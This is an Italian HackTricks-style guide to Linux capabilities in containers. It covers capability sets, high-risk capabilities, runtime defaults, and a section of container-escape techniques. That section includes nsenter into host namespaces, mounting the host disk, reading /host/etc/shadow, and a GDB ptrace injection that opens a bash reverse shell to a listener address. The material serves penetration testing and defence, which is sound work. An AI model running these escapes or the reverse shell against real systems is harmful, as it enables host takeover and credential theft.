# <span class="translation-source-anchor" id="linux-capabilities-in-containers"></span>Le capability di Linux nei container

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

Le capability di Linux sono uno degli elementi più importanti della sicurezza dei container, perché rispondono a una domanda sottile ma fondamentale: **che cosa significa davvero «root» all'interno di un container?** Su un normale sistema Linux, storicamente l'UID 0 implicava un insieme di privilegi molto ampio. Nei kernel moderni, questi privilegi sono suddivisi in unità più piccole chiamate capability. Un processo può essere eseguito come root e tuttavia non disporre di molte operazioni potenti se le capability pertinenti sono state rimosse. <sup>[[1]](#references)</sup>

I container si basano molto su questa distinzione. Per ragioni di compatibilità o semplicità, molti carichi di lavoro vengono ancora avviati come UID 0 all'interno del container. Senza rimuovere alcune capability, sarebbe troppo pericoloso. Rimuovendo alcune capability, un processo root in un container può comunque svolgere molte attività ordinarie al suo interno, pur non potendo eseguire operazioni del kernel più sensibili. Ecco perché il fatto che una shell nel container mostri `uid=0(root)` non significa automaticamente «root sull'host» e nemmeno «privilegi estesi sul kernel». È l'insieme di capability a determinare il valore effettivo di quell'identità root.

Per consultare la documentazione completa sulle capability di Linux e numerosi esempi di uso improprio, vedere:

{{#ref}}
../../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="operation"></span>Operazione

Le capability sono registrate in diversi insiemi, tra cui permitted, effective, inheritable, ambient e bounding. Per molte valutazioni dei container, la semantica esatta di ciascun insieme a livello di kernel è meno importante della domanda pratica finale: **quali operazioni privilegiate può eseguire correttamente questo processo in questo momento e quali ulteriori privilegi può ancora acquisire?** <sup>[[1]](#references)</sup>

Questo è importante perché molte tecniche di evasione dal container sono in realtà problemi legati alle capability mascherati da problemi dei container. Un carico di lavoro con `CAP_SYS_ADMIN` può accedere a una quantità enorme di funzionalità del kernel che un normale processo root in un container non dovrebbe toccare. Un carico di lavoro con `CAP_NET_ADMIN` diventa molto più pericoloso se condivide anche lo spazio dei nomi di rete dell'host. Un carico di lavoro con `CAP_SYS_PTRACE` diventa molto più interessante se può vedere i processi dell'host tramite la condivisione del PID dell'host. In Docker o Podman può apparire come `--pid=host`; in Kubernetes di solito appare come `hostPID: true`.

In altre parole, l'insieme di capability non può essere valutato isolatamente. Va considerato insieme agli spazi dei nomi, a seccomp e ai criteri MAC.

## <span class="translation-source-anchor" id="lab"></span>Laboratorio

Un modo molto diretto per ispezionare le capability all'interno di un container è:

```bash
docker run --rm -it debian:stable-slim bash
apt-get update && apt-get install -y libcap2-bin
capsh --print
```

È anche possibile confrontare un container più restrittivo con uno a cui sono state aggiunte tutte le capability:

```bash
docker run --rm debian:stable-slim sh -c 'grep CapEff /proc/self/status'
docker run --rm --cap-add=ALL debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

Per vedere l'effetto di un'aggiunta circoscritta, prova a rimuovere tutto e ad aggiungere di nuovo una sola funzionalità:

```bash
docker run --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

Questi piccoli esperimenti aiutano a dimostrare che un runtime non si limita ad attivare o disattivare un booleano chiamato "privileged". Determina l'effettiva superficie dei privilegi disponibile al processo.

## <span class="translation-source-anchor" id="high-risk-capabilities"></span>Funzionalità ad alto rischio

Le funzionalità diventano primitive di evasione solo quando la loro operazione raggiunge una **risorsa controllata dall'host**. Le combinazioni ad alto rischio che ricorrono più spesso sono:

- **`CAP_SYS_ADMIN`** insieme a un PID dell'host, un dispositivo a blocchi o un percorso scrivibile per il controllo del kernel. Per entrare in uno spazio dei nomi di mount di destinazione è inoltre necessario `CAP_SYS_CHROOT`; per montare un filesystem basato su dispositivi a blocchi è necessario `CAP_SYS_ADMIN` nello spazio dei nomi utente iniziale.
- **`CAP_SYS_PTRACE`** insieme alla visibilità dei PID dell'host e a un processo dell'host a cui collegarsi. `CAP_SYS_ADMIN` non è necessario per l'iniezione tramite ptrace.
- **`CAP_DAC_OVERRIDE` o `CAP_DAC_READ_SEARCH`** insieme a un filesystem dell'host raggiungibile. Queste funzionalità aggirano controlli DAC diversi, ma non creano una vista del filesystem dell'host.
- **`CAP_SYS_MODULE`** nello spazio dei nomi utente iniziale, insieme a un modulo accettato e compatibile con il kernel. I normali container Linux condividono il kernel del nodo; i runtime basati su VM o su kernel in spazio utente modificano questo confine.
- **`CAP_MKNOD`** nello spazio dei nomi utente iniziale, insieme a un dispositivo host reale già consentito dal cgroup dei dispositivi. Creare un nodo non aggira il cgroup dei dispositivi.
- **`CAP_SYS_RAWIO`** insieme a un'interfaccia esposta e utilizzabile per la memoria, le porte I/O, il PCI o il controllo dei dispositivi.
- **`CAP_SYS_BOOT`** insieme allo spazio dei nomi PID iniziale per riavviare l'host, oppure a un percorso kexec utilizzabile e consentito per sostituire il kernel.
- **`CAP_NET_ADMIN`** nello spazio dei nomi di rete dell'host per controllare direttamente lo stato della rete del nodo. **`CAP_NET_RAW`** può contribuire a un'evasione specifica del protocollo, ma i socket raw da soli non consentono di ottenere una shell sul nodo.

`CAP_SYS_CHROOT` non è deliberatamente elencata come funzionalità di evasione autonoma. Può essere richiesta da `setns()` per lo spazio dei nomi di mount e può facilitare l'uso di un albero dell'host già accessibile, ma `chroot()` da sola non espone quell'albero né concede nuovi permessi sul filesystem. Analogamente, `CAP_BPF` e `CAP_PERFMON` espongono potenti strumenti di telemetria e una superficie d'attacco del kernel, ma, in assenza di una vulnerabilità separata del kernel, le loro normali operazioni non costituiscono metodi generici di evasione dai container.

## <span class="translation-source-anchor" id="runtime-usage"></span>Uso dei runtime

Docker, Podman, gli stack basati su containerd e CRI-O usano tutti i controlli delle capability, ma le impostazioni predefinite e le interfacce di gestione differiscono. Docker le espone direttamente tramite flag come `--cap-drop` e `--cap-add`. Podman offre controlli simili e spesso li combina con l'esecuzione rootless come ulteriore livello di sicurezza. Kubernetes gestisce l'aggiunta e la rimozione delle capability tramite il `securityContext` del Pod o del container; i runtime di livello inferiore esprimono gli insiemi risultanti nella configurazione del runtime OCI. Anche gli ambienti per container di sistema, come LXC e Incus, si affidano al controllo delle capability, ma la loro integrazione più ampia con l'host può indurre gli operatori ad allentare le impostazioni predefinite più di quanto farebbero per un container applicativo. <sup>[[2]](#references)</sup> <sup>[[3]](#references)</sup> <sup>[[4]](#references)</sup> <sup>[[5]](#references)</sup> <sup>[[6]](#references)</sup>

Lo stesso principio vale per tutti: una capability che è tecnicamente possibile concedere non è necessariamente una capability da concedere. Molti incidenti reali iniziano quando un operatore aggiunge una capability solo perché un carico di lavoro non funzionava con una configurazione più rigorosa e il team aveva bisogno di una soluzione rapida.

## <span class="translation-source-anchor" id="misconfigurations"></span>Configurazioni errate

L'errore più evidente è **`--cap-add=ALL`** nelle CLI in stile Docker/Podman, ma non è l'unico. In pratica, un problema più comune è concedere una o due capacità estremamente potenti, in particolare `CAP_SYS_ADMIN`, per «far funzionare l'applicazione» senza comprendere anche le implicazioni relative a namespace, seccomp e mount. Un'altra modalità di errore comune consiste nel combinare capacità aggiuntive con la condivisione dei namespace dell'host. In Docker o Podman, questo può manifestarsi con `--pid=host`, `--network=host` o `--userns=host`; in Kubernetes, l'esposizione equivalente si verifica in genere tramite impostazioni del workload come `hostPID: true` o `hostNetwork: true`. Ognuna di queste combinazioni modifica ciò su cui la capacità può effettivamente agire.

È anche comune che gli amministratori credano che, poiché un workload non è completamente `--privileged`, sia comunque soggetto a vincoli significativi. A volte è vero, ma in altri casi la configurazione effettiva è già abbastanza vicina a quella privilegiata da rendere operativamente irrilevante la distinzione.

## <span class="translation-source-anchor" id="abuse"></span>Sfruttare

Iniziate registrando gli insiemi effettivi, la mappatura dello user namespace, lo stato di seccomp, i namespace, i mount e i dispositivi. Il nome di una capacità, senza questo contesto, non dimostra che sia possibile evadere dal container:

```bash
capsh --print
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
ls -l /proc/self/ns
findmnt
```

### <span class="translation-source-anchor" id="cap_sys_admin-namespaces-and-block-devices"></span>`CAP_SYS_ADMIN`: namespace e dispositivi a blocchi

Con la visibilità dei PID dell'host, `CAP_SYS_ADMIN` può entrare nei namespace dell'host. L'operazione sul mount namespace richiede anche `CAP_SYS_CHROOT` nello user namespace del chiamante.

**Verificate la capacità e le misure di confinamento:**

```bash
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
```

**Esaminate il target:** verificate la condivisione dei PID dell'host dalla configurazione del container/Pod oppure da un elenco inequivocabile dei processi dell'host, quindi esaminate i namespace del target. Anche nei namespace PID privati esiste un PID 1 locale, quindi la sua sola presenza non dimostra che i PID dell'host siano condivisi.

```bash
ps -eo pid,user,comm,args
target_pid=1
tr '\0' ' ' <"/proc/${target_pid}/cmdline"; echo
ls -l "/proc/${target_pid}/ns/"{mnt,pid,net,ipc,uts,user}
```

**Sfruttate il percorso tramite namespace:**

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh
id
findmnt /
```

I controlli delle capacità devono avere esito positivo negli user namespace proprietari dei target. `--pid=host` o `hostPID: true` in Kubernetes fornisce visibilità, ma non le capacità.

Per il percorso alternativo tramite dispositivo a blocchi, **individuate** i candidati, quindi **sfruttate** il filesystem accessibile montando prima in sola lettura il candidato convalidato:

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/vda1  # Replace with the validated candidate.
mkdir -p /mnt/hostdisk
mount -o ro "${node_root_device}" /mnt/hostdisk
cat /mnt/hostdisk/etc/hostname
umount /mnt/hostdisk
```

Il nodo del dispositivo deve esistere, il cgroup dei dispositivi deve consentirne l'accesso e i mount di filesystem a blocchi richiedono `CAP_SYS_ADMIN` nello user namespace iniziale. Una root dell'host già montata tramite bind in `/host` consente l'accesso all'host **senza** `CAP_SYS_ADMIN`; `chroot /host` è solo una comodità e richiede separatamente `CAP_SYS_CHROOT`.

### <span class="translation-source-anchor" id="reachable-host-root-direct-filesystem-execution"></span>Root dell'host raggiungibile: esecuzione diretta dal filesystem

Se la root dell'host è già montata in `/host`, verificate prima il mount, quindi usate direttamente l'accesso esistente. Questo percorso non dipende da `CAP_SYS_ADMIN`:

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
ls -la /host
chroot /host /bin/bash
```

Se `chroot()` non è disponibile, ma il binario dell'host è compatibile con l'architettura e il loader del container, spesso è possibile richiamarlo direttamente tramite l'albero montato:

```bash
/host/bin/bash -p
export PATH=/host/usr/sbin:/host/usr/bin:/host/sbin:/host/bin:$PATH
```

Le letture e le scritture dirette in `/host` costituiscono già una compromissione del filesystem dell'host. `chroot()` o l'esecuzione di un binario dell'host rendono solo più comodo tale accesso; nessuna delle due operazioni crea il mount dell'host né aggira un mount in sola lettura o una policy MAC.

### <span class="translation-source-anchor" id="cap_sys_ptrace-host-process-injection"></span>`CAP_SYS_PTRACE`: iniezione in un processo dell'host

Con la visibilità dei PID dell'host e `CAP_SYS_PTRACE` nello user namespace del target, GDB può fare in modo che un processo approvato dell'host invochi `system()`. `CAP_SYS_ADMIN` non è necessaria.

**Verificate la capacità e i controlli sull'attach:**

```bash
capsh --print | grep cap_sys_ptrace
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
```

**Individuate e selezionate un target sacrificabile:** verificate la condivisione dei PID dell'host dalla configurazione o da un elenco inequivocabile dei processi del nodo; non selezionate mai il PID 1 o un daemon critico.

```bash
ps -eo pid,user,comm,args
target_pid=<approved-lab-process-pid>
readlink "/proc/${target_pid}/exe"
grep -E '^(Name|Uid|Gid|TracerPid|NoNewPrivs|Seccomp):' \
  "/proc/${target_pid}/status"
```

**Sfruttate il processo selezionato:**

```bash
# On a reachable assessment system:
nc -lvnp 4444

# In the container:
callback_ip=192.0.2.10
callback_port=4444
gdb -q -nx -batch -p "${target_pid}" \
  -ex "call (int) system(\"bash -c 'bash -i >& /dev/tcp/${callback_ip}/${callback_port} 0>&1'\")" \
  -ex detach
```

Il target deve consentire l’attach e avere un simbolo `system()` utilizzabile e un percorso al payload Bash. Yama, lo stato non dumpable, seccomp, gli user namespace e le policy MAC possono bloccare la catena. GDB arresta il target mentre è collegato, quindi usa solo un processo di laboratorio sacrificabile.

### <span class="translation-source-anchor" id="cap_dac_override-and-cap_dac_read_search-protected-host-files"></span>`CAP_DAC_OVERRIDE` e `CAP_DAC_READ_SEARCH`: file host protetti

Queste capability non espongono il filesystem host. Se `/host` è già un mount dell’host, `CAP_DAC_READ_SEARCH` può aggirare i controlli DAC di lettura/ricerca e `CAP_DAC_OVERRIDE` può inoltre aggirare i normali controlli di scrittura:

**Verifica le capability:**

```bash
capsh --print | grep -E 'cap_dac_override|cap_dac_read_search'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**Enumera il filesystem host esposto e i permessi del target:**

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
stat -c 'owner=%u:%g mode=%A path=%n' \
  /host/etc/shadow /host/root /host/var/lib/kubelet 2>/dev/null
find /host/var/lib/kubelet -maxdepth 3 -type f -readable -ls 2>/dev/null | head
```

**Prova gli aggiramenti dei controlli di lettura e scrittura** in un ambiente di laboratorio sacrificabile:

```bash
head -n 1 /host/etc/shadow
printf 'DAC proof from uid=%s\n' "$(id -u)" >/host/root/ht-dac-proof
rm /host/root/ht-dac-proof
```

Un mount in sola lettura e le regole LSM restano applicabili. `CAP_DAC_READ_SEARCH` autorizza anche `open_by_handle_at()`, ma per un’evasione dal container come Shocker serve inoltre un file descriptor di mount per lo stesso filesystem sottostante, handle validi o individuabili, un layout compatibile di filesystem/storage e l’assenza di blocchi da parte del runtime o dell’LSM. Non fornisce accesso arbitrario a tutti i filesystem esterni al mount namespace.

### <span class="translation-source-anchor" id="cap_sys_module-shared-kernel-execution"></span>`CAP_SYS_MODULE`: esecuzione nel kernel condiviso

In un normale container Linux, un modulo accettato viene eseguito nel kernel host condiviso.

**Verifica la capability e l’ambito dello user namespace:**

```bash
capsh --print | grep cap_sys_module
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Elenca i prerequisiti per il caricamento dei moduli:**

```bash
uname -r
cat /proc/sys/kernel/modules_disabled
cat /sys/kernel/security/lockdown 2>/dev/null
grep -E 'CONFIG_MODULES=|CONFIG_MODULE_SIG(_FORCE)?=' \
  "/boot/config-$(uname -r)" 2>/dev/null
modinfo /lab/ht-proof.ko
```

**Sfrutta la capability solo con un modulo di prova compatibile e verificato in precedenza, su un nodo sacrificabile:**

```bash
insmod /lab/ht-proof.ko
grep '^ht_proof ' /proc/modules
rmmod ht_proof
```

La capability deve essere effettiva nell’user namespace iniziale. La versione e la configurazione del kernel, le firme dei moduli, il lockdown, seccomp e le policy LSM devono consentire il caricamento. Kata, gVisor, l’isolamento Hyper-V e runtime simili modificano il confine del kernel raggiunto dal workload.

### <span class="translation-source-anchor" id="cap_mknod-create-a-permitted-device-handle"></span>`CAP_MKNOD`: crea un handle di dispositivo consentito

`CAP_MKNOD` crea un nodo di dispositivo, ma non aggira il device cgroup. La creazione di dispositivi non è namespaced, quindi la capability deve essere effettiva nell’user namespace iniziale.

**Verifica la capability e l’ambito dello user namespace:**

```bash
capsh --print | grep cap_mknod
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Elenca i dispositivi effettivi, i relativi numeri major/minor e ogni allowlist cgroup v1 visibile:**

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS 2>/dev/null
for device_file in /sys/class/block/*/dev; do
  printf '%s %s\n' "${device_file}" "$(cat "${device_file}")"
done
cat /sys/fs/cgroup/devices/devices.list 2>/dev/null
```

**Sfrutta in sola lettura un candidato convalidato della famiglia ext:**

```bash
node_block_name=vda1                       # Replace with the validated candidate.
device_numbers=$(cat "/sys/class/block/${node_block_name}/dev")
device_major=${device_numbers%:*}
device_minor=${device_numbers#*:}
mknod /dev/ht-node-root b "${device_major}" "${device_minor}"
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Per gli altri filesystem serve uno strumento corrispondente in sola lettura; per montare il dispositivo serve anche `CAP_SYS_ADMIN`. `Operation not permitted` all’apertura del nodo creato di solito indica che il device cgroup continua a bloccarlo. In cgroup v2, l’accesso ai dispositivi è comunemente applicato tramite BPF e non esiste alcun file `devices.list`, quindi l’apertura riuscita è il test decisivo.

### <span class="translation-source-anchor" id="cap_sys_rawio-exposed-raw-io-interface"></span>`CAP_SYS_RAWIO`: interfaccia di I/O raw esposta

Non esiste un payload generico portabile: indirizzi validi ed effetti dipendono dall’hardware e dalla configurazione del kernel.

**Verifica l'ambito delle capability e dello user namespace:**

```bash
capsh --print | grep cap_sys_rawio
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Elenca le interfacce raw, l'hardware e i driver esposti:**

```bash
ls -l /dev/mem /dev/port 2>/dev/null
lspci -nnk 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

**Sfrutta la vulnerabilità solo con una prova approvata per il dispositivo e l'intervallo di indirizzi identificati.** Se `/dev/mem` è l'interfaccia approvata per il laboratorio, questo modello dimostra la divulgazione della memoria del nodo senza stamparne il contenuto:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

L'indirizzo deve provenire dalla mappa hardware del laboratorio, perché la lettura di alcune regioni MMIO può avere effetti collaterali. Un comando generico di scrittura in memoria sarebbe fuorviante e pericoloso: lo stesso indirizzo può essere innocuo su una macchina e controllare l'hardware o la memoria del kernel su un'altra. I cgroup dei dispositivi, i permessi del filesystem, le restrizioni di `/dev/mem`, il blocco del kernel, la virtualizzazione e le policy LSM impediscono spesso un accesso utile.

### <span class="translation-source-anchor" id="cap_sys_boot-namespace-reboot-or-kernel-replacement"></span>`CAP_SYS_BOOT`: riavvio del namespace o sostituzione del kernel

In un namespace PID privato, `reboot()` termina il processo init di quel namespace invece di riavviare l'host. L'impatto del riavvio dell'host richiede quindi il namespace PID iniziale, normalmente tramite la condivisione dei PID dell'host. Un percorso kexec richiede inoltre un'immagine del kernel compatibile e una policy di blocco/firma permissiva:

**Verifica la capability:**

```bash
capsh --print | grep cap_sys_boot
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**Elenca i prerequisiti per il namespace PID e kexec:** verifica la condivisione dei PID dell'host dalla configurazione del workload, perché un collegamento al namespace PID da solo non rivela se si tratta del namespace iniziale del nodo.

```bash
ps -p 1 -o pid,user,comm,args
readlink /proc/self/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

**Sfrutta la vulnerabilità solo se il riavvio di un nodo di laboratorio sacrificabile è l'obiettivo esplicito dell'esercitazione:**

```bash
sync
reboot -f
```

Non eseguire quel comando né caricare un kernel su un nodo condiviso solo per dimostrare la capability. In un namespace PID privato, termina soltanto il processo init di quel namespace e non dimostra un impatto sull'host.

### <span class="translation-source-anchor" id="cap_net_admin-and-cap_net_raw-host-network-paths"></span>`CAP_NET_ADMIN` e `CAP_NET_RAW`: percorsi verso la rete dell'host

`CAP_NET_ADMIN` agisce solo sul namespace di rete corrente.

**Verifica le capability e le restrizioni:**

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**Elenca la rete corrente e verifica la rete dell'host dalla configurazione del workload:**

```bash
readlink /proc/self/ns/net
ip -brief address
ip route
nft list ruleset 2>/dev/null || iptables-save 2>/dev/null
```

**Metti alla prova `CAP_NET_ADMIN` in modo reversibile:** con la rete dell'host, l'interfaccia temporanea è un'interfaccia del nodo.

```bash
ip link add ht-net-admin-proof type dummy
ip addr add 192.0.2.1/32 dev ht-net-admin-proof
ip link set ht-net-admin-proof up
ip -brief addr show ht-net-admin-proof
ip link delete ht-net-admin-proof
```

`CAP_NET_RAW` consente l'uso di socket RAW e PACKET, ma non fornisce una shell generica sull'host. Per **elencare** la catena GCE documentata, verifica il percorso verso i metadati e acquisisci il traffico per stabilire se quello dell'agent guest in chiaro è osservabile:

```bash
ip route get 169.254.169.254
tcpdump -ni any -c 20 'host 169.254.169.254'
```

Se sono presenti i prerequisiti corrispondenti, **sfrutta** la catena specifica dell'ambiente come documentato in [GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html): acquisisci la richiesta e lo stato della sequenza, inietta la risposta contraffatta dei metadati contenente una chiave SSH, quindi verifica l'accesso all'host. La catena richiedeva root, la rete dell'host, `CAP_NET_ADMIN`, `CAP_NET_RAW`, traffico in chiaro verso i metadati GCE e una richiesta dell'agent guest soggetta a race condition; i moderni sistemi di trasporto o il comportamento dell'agent possono impedirla.

### <span class="translation-source-anchor" id="local-origin-restrictions-and-interface-addresses"></span>Restrizioni sull'origine locale e indirizzi delle interfacce

Un listener può rifiutare le connessioni con origine `127.0.0.1` ma non considerare un altro indirizzo assegnato allo stesso namespace di rete. Se il listener è raggiungibile da quell'interfaccia, confronta una connessione loopback con una associata a un indirizzo locale esistente non loopback. `CAP_NET_ADMIN` può consentire la configurazione delle interfacce nel namespace corrente, ma non è necessaria se è già assegnato un indirizzo appropriato. `CAP_NET_RAW` non è un prerequisito per una normale connessione TCP. Questo è un errore di classificazione dell’indirizzo di origine, non un’evasione dal container né una prova che l’applicazione autorizzerà una richiesta privilegiata.<sup>[[1]](#references)[[7]](#references)</sup>

Per un listener WebSocket, una risposta HTTP valida `101 Switching Protocols` conferma che l’handshake iniziale è stato completato; un successivo errore a livello applicativo può indicare che la connessione ha raggiunto il gestore. Nessuna delle due risposte dimostra che l’autenticazione o l’operazione richiesta siano riuscite.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Verifiche

L’obiettivo dei controlli sulle capability non è solo riversare i valori grezzi, ma capire se il processo dispone di privilegi sufficienti affinché la situazione attuale di namespace e mount diventi pericolosa.

```bash
capsh --print                    # Human-readable capability sets and securebits
grep '^Cap' /proc/self/status    # Raw kernel capability bitmasks
```

Ecco cosa è interessante:

- `capsh --print` è il modo più semplice per individuare capability ad alto rischio come `cap_sys_admin`, `cap_sys_ptrace`, `cap_net_admin` o `cap_sys_module`.
- La riga `CapEff` in `/proc/self/status` indica ciò che è effettivamente attivo adesso, non solo ciò che potrebbe essere disponibile in altri set.
- Un dump delle capability diventa molto più importante se il container condivide anche i namespace PID, di rete o utente dell’host, oppure dispone di mount dell’host scrivibili.

Dopo aver raccolto le informazioni grezze sulle capability, il passo successivo è interpretarle. Chiediti se il processo è root, se sono attivi i namespace utente, se i namespace dell’host sono condivisi, se seccomp è in modalità enforcing e se AppArmor o SELinux continuano a limitare il processo. Un set di capability, da solo, racconta solo una parte della storia, ma spesso è proprio ciò che spiega perché un breakout da un container riesce e un altro fallisce pur partendo da una situazione apparentemente identica.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Impostazioni predefinite del runtime

| Runtime / piattaforma | Stato predefinito | Comportamento predefinito | Indebolimenti manuali comuni |
| --- | --- | --- | --- |
| Motore Docker | Set di capability ridotto per impostazione predefinita | Docker mantiene una lista predefinita di capability consentite e rimuove le altre | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--cap-add=ALL`, `--privileged` |
| Podman | Set di capability ridotto per impostazione predefinita | I container Podman non sono privilegiati per impostazione predefinita e usano un modello di capability ridotto | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--privileged` |
| Kubernetes | Eredita le impostazioni predefinite del runtime, salvo modifiche | Se non viene specificato `securityContext.capabilities`, il container ottiene il set predefinito di capability dal runtime | `securityContext.capabilities.add`, senza `drop: [\"ALL\"]`, `privileged: true` |
| containerd / CRI-O in Kubernetes | Di solito, il valore predefinito del runtime | Il set effettivo dipende dal runtime e dalla specifica del Pod | come nella riga Kubernetes; anche la configurazione diretta OCI/CRI può aggiungere capability in modo esplicito |

Per Kubernetes, il punto importante è che l'API non definisce un unico set predefinito universale di capability. Se il Pod non aggiunge né rimuove capability, il carico di lavoro eredita il valore predefinito del runtime per quel nodo.

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [capabilities(7) - pagina di manuale Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [2] [Open Container Initiative - configurazione dei container Linux](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md#process)
- [3] [Docker Docs - Runtime privilege and Linux capabilities](https://docs.docker.com/engine/containers/run/#runtime-privilege-and-linux-capabilities)
- [4] [Documentazione di Kubernetes - Impostare le capability per un container](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/#set-capabilities-for-a-container)
- [5] [Documentazione di Podman - `--cap-add` e `--cap-drop`](https://docs.podman.io/en/latest/markdown/podman-run.1.html#cap-add-capability)
- [6] [Documentazione di Incus - Sicurezza](https://linuxcontainers.org/incus/docs/main/explanation/security/)
- [7] [ip(7) - Implementazione del protocollo IPv4 di Linux](https://man7.org/linux/man-pages/man7/ip.7.html)
- [8] [RFC 6455 - Il protocollo WebSocket](https://www.rfc-editor.org/rfc/rfc6455.html)
